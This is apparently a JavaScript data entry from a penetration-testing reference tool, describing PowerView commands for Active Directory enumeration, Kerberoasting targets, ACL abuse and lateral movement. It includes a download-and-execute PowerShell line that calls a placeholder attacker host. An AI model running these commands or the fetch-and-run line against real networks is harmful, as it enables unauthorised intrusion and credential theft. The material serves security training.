// NullPath Tool — PowerView (Expanded)
import { ToolCategory, ToolTier, Difficulty, HTBFrequency, AttackPhase } from '../schema.js';
export default {
  id: 'powerview', name: 'PowerView', category: ToolCategory.ACTIVE_DIRECTORY, tier: ToolTier.TIER_2,
  platforms: ['Windows'], website: 'https://github.com/PowerShellMafia/PowerSploit', github: 'https://github.com/PowerShellMafia/PowerSploit',
  attackPhases: [AttackPhase.POST_EXPLOIT],
  whatItIs: {
    oneLiner: 'PowerShell AD enumeration toolkit — enumerate users, groups, ACLs, and trust relationships.',
    longDescription: 'PowerView (part of PowerSploit) is a PowerShell tool for Active Directory reconnaissance and exploitation. It queries AD using LDAP and provides cmdlets for enumerating users, groups, computers, GPOs, ACLs, and domain trusts. Operates purely in-memory — no binaries to drop on disk.',
    keyCapabilities: [
      'User and group enumeration', 'Computer enumeration', 'GPO analysis', 'ACL enumeration',
      'Domain trust mapping', 'Find local admin access', 'Kerberoastable accounts', 'In-memory execution',
    ],
  },
  installation: { methods: [{ platform: 'PowerShell', command: 'IEX(New-Object Net.WebClient).DownloadString("http://ATTACKER/PowerView.ps1")', notes: 'Load directly into memory' }], verifyCommand: 'Get-DomainUser | Select-Object samaccountname', requiredPrivileges: 'Domain user (most), Admin for some' },
  coreConcepts: [
    { name: 'Key Cmdlets', items: [
      { flag: 'Get-DomainUser', name: 'Users', description: 'Enumerate all domain users', difficulty: Difficulty.BEGINNER },
      { flag: 'Get-DomainGroup', name: 'Groups', description: 'Enumerate domain groups', difficulty: Difficulty.BEGINNER },
      { flag: 'Get-DomainComputer', name: 'Computers', description: 'Enumerate domain computers', difficulty: Difficulty.BEGINNER },
      { flag: 'Get-DomainGPO', name: 'GPOs', description: 'Enumerate Group Policy Objects', difficulty: Difficulty.INTERMEDIATE },
      { flag: 'Find-LocalAdminAccess', name: 'Local Admin', description: 'Find machines where you have local admin', difficulty: Difficulty.INTERMEDIATE },
      { flag: 'Get-DomainObjectAcl', name: 'ACLs', description: 'Enumerate object ACLs (permissions)', difficulty: Difficulty.INTERMEDIATE },
      { flag: 'Get-DomainTrust', name: 'Trusts', description: 'Map domain trust relationships', difficulty: Difficulty.INTERMEDIATE },
      { flag: 'Invoke-Kerberoast', name: 'Kerberoast', description: 'Request TGS for service accounts', difficulty: Difficulty.INTERMEDIATE },
    ]},
  ],
  beginnerUsage: [
    { title: 'Enumerate All Users', command: 'Get-DomainUser | Select-Object samaccountname, description, memberof', explanation: 'List all domain users with descriptions and group membership. Descriptions often contain passwords!', output: 'samaccountname  description              memberof\n--------------  -----------              --------\nadmin           Built-in admin           Domain Admins\nsvc_backup      Backup service acct      Backup Operators\nj.smith         Password: Summer2024!    HR Users', nextStep: 'Check descriptions for passwords. Check group memberships for privilege.' },
    { title: 'Enumerate Domain Admins', command: 'Get-DomainGroupMember -Identity "Domain Admins" | Select-Object MemberName', explanation: 'List all members of Domain Admins group.' },
    { title: 'Find Kerberoastable Accounts', command: 'Get-DomainUser -SPN | Select-Object samaccountname, serviceprincipalname', explanation: 'Find accounts with Service Principal Names — targets for Kerberoasting.' },
  ],
  intermediateUsage: [
    { title: 'Find Local Admin Access', command: 'Find-LocalAdminAccess -Verbose', explanation: 'Discover which machines in the domain you have local admin on. Critical for lateral movement.' },
    { title: 'Enumerate ACLs', command: 'Get-DomainObjectAcl -Identity "Domain Admins" -ResolveGUIDs | Where-Object { $_.ActiveDirectoryRights -match "GenericAll|WriteDacl|WriteOwner" }', explanation: 'Find who has dangerous permissions over Domain Admins group.' },
    { title: 'Map Trust Relationships', command: 'Get-DomainTrust', explanation: 'Discover domain trusts for cross-domain attacks.' },
  ],
  commonMistakes: [
    { mistake: 'Not checking user descriptions', why: 'Admins often store passwords in AD user description fields.', fix: 'Always: Get-DomainUser | Select samaccountname, description | Where description' },
    { mistake: 'Only looking at Domain Admins', why: 'Server Operators, Backup Operators, Account Operators also have privesc paths.', fix: 'Check ALL privileged groups: Get-DomainGroup | Where AdminCount -eq 1' },
    { mistake: 'Not running Find-LocalAdminAccess', why: 'You may have local admin on machines you don\'t know about.', fix: 'Run Find-LocalAdminAccess early — it reveals lateral movement paths.' },
  ],
  seeAlso: { tools: ['bloodhound', 'crackmapexec', 'rubeus', 'mimikatz'], technologies: [], externalLinks: [] },
};
